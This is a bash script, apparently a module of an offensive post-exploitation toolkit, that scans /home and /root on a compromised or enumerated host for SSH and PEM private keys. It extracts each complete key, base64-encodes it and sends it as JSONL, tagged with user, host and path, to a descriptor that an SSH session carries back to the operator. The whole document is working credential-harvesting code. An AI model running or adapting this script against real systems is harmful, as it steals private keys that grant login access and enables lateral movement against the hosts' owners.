#!/usr/bin/env bash
# key-harvest.sh — bounded, read-only extraction of complete private-key blobs.
#
# Records are written only to a caller-opened descriptor (ARANUM_HARVEST_FD).
# The SSH battery maps that descriptor to its stdout transport, so this script
# never creates or changes a file on the enumerated host.
set -uo pipefail

FS_ROOT="${ARANUM_FS_ROOT:-/}"
MAX_BYTES="${ARANUM_KEY_MAX_BYTES:-65536}"
MAX_FILES="${ARANUM_KEY_MAX_FILES:-200}"
HARVEST_FD="${ARANUM_HARVEST_FD:-}"
HARVEST_PREFIX="${ARANUM_HARVEST_PREFIX:-}"
SOURCE_HOST="${ARANUM_SOURCE_HOST:-$(hostname 2>/dev/null || printf unknown)}"

usage() {
    cat <<EOF
Usage: ${0##*/} [--root DIR] [--max-bytes N] [--max-files N]

Read-only private-key collector. JSONL records are emitted to the already-open
descriptor in ARANUM_HARVEST_FD; ordinary stdout contains provenance only.
EOF
}

while [[ $# -gt 0 ]]; do
    case "$1" in
        --root) FS_ROOT="${2:?--root needs a directory}"; shift 2 ;;
        --max-bytes) MAX_BYTES="${2:?--max-bytes needs a value}"; shift 2 ;;
        --max-files) MAX_FILES="${2:?--max-files needs a value}"; shift 2 ;;
        -h|--help) usage; exit 0 ;;
        *) printf '%s: unknown arg: %s\n' "${0##*/}" "$1" >&2; exit 2 ;;
    esac
done

[[ "$MAX_BYTES" =~ ^[0-9]+$ ]] && (( MAX_BYTES > 0 && MAX_BYTES <= 65536 )) || {
    printf '%s: --max-bytes must be in 1..65536\n' "${0##*/}" >&2; exit 2;
}
[[ "$MAX_FILES" =~ ^[0-9]+$ ]] && (( MAX_FILES > 0 && MAX_FILES <= 1000 )) || {
    printf '%s: --max-files must be in 1..1000\n' "${0##*/}" >&2; exit 2;
}

json_escape() {
    local value="$1"
    value="${value//\\/\\\\}"
    value="${value//\"/\\\"}"
    value="${value//$'\n'/\\n}"
    value="${value//$'\r'/\\r}"
    value="${value//$'\t'/\\t}"
    printf '%s' "$value"
}

emit_key() {
    local user="$1" principal="$2" scope="$3" secret_b64="$4" path="$5" bound="$6"
    [[ "$HARVEST_FD" =~ ^[0-9]+$ ]] || return 0
    [[ -e "/proc/$$/fd/$HARVEST_FD" || -e "/dev/fd/$HARVEST_FD" ]] || return 0
    local domain="" authority="" proof="" credential_type="evidence"
    if [[ "$bound" == true ]]; then
        authority="$SOURCE_HOST"; proof="ssh-private-key-path"; credential_type="os-auth"
    fi
    printf '%s{"schema":"harvest-1","kind":"key","user":"%s","principal":"%s","auth_scope":"%s","domain":"%s","authority":"%s","credential_type":"%s","os_auth_proof":"%s","secret_b64":"%s","source_host":"%s","source_path":"%s","confidence":"high","bound":%s}\n' \
        "$HARVEST_PREFIX" "$(json_escape "$user")" "$(json_escape "$principal")" "$scope" \
        "$domain" "$(json_escape "$authority")" "$credential_type" "$proof" "$secret_b64" \
        "$(json_escape "$SOURCE_HOST")" "$(json_escape "$path")" "$bound" >&"$HARVEST_FD"
}

logical_path() {
    local path="$1" root="${FS_ROOT%/}"
    if [[ -n "$root" && "$root" != "/" && "$path" == "$root"/* ]]; then
        printf '/%s' "${path#"$root"/}"
    else
        printf '%s' "$path"
    fi
}

declare -a roots=()
for candidate in "${FS_ROOT%/}/home" "${FS_ROOT%/}/root"; do
    [[ -d "$candidate" ]] && roots+=("$candidate")
done
[[ ${#roots[@]} -gt 0 ]] || exit 0

count=0
while IFS= read -r file; do
    (( count < MAX_FILES )) || break
    [[ -r "$file" ]] || continue
    size=$(wc -c < "$file" 2>/dev/null) || continue
    (( size > 0 && size <= MAX_BYTES )) || continue
    grep -aqE '^-----BEGIN (OPENSSH |RSA |EC |DSA )?PRIVATE KEY-----\r?$' "$file" 2>/dev/null || continue
    secret_b64=$(
        awk '
            /^-----BEGIN (OPENSSH |RSA |EC |DSA )?PRIVATE KEY-----\r?$/ { capture=1 }
            capture { print }
            capture && /^-----END (OPENSSH |RSA |EC |DSA )?PRIVATE KEY-----\r?$/ { exit }
        ' "$file" 2>/dev/null | base64 | tr -d '\n'
    )
    [[ -n "$secret_b64" ]] || continue
    decoded_size=$(( (${#secret_b64} * 3) / 4 ))
    (( decoded_size <= MAX_BYTES )) || continue

    path=$(logical_path "$file")
    user=""; principal=""; scope="unknown"; bound=false
    case "$path" in
        /home/*/.ssh/*)
            rel="${path#/home/}"; user="${rel%%/*}"
            principal="$user"; scope="local"; bound=true ;;
        /root/.ssh/*)
            user="root"; principal="root"; scope="local"; bound=true ;;
    esac
    printf '[+] complete private key: %s (bound=%s)\n' "$path" "$bound"
    emit_key "$user" "$principal" "$scope" "$secret_b64" "$path" "$bound"
    count=$((count + 1))
done < <(find "${roots[@]}" -xdev -type f -size -"$((MAX_BYTES + 1))"c -readable \
          2>/dev/null | LC_ALL=C sort | head -n "$MAX_FILES")
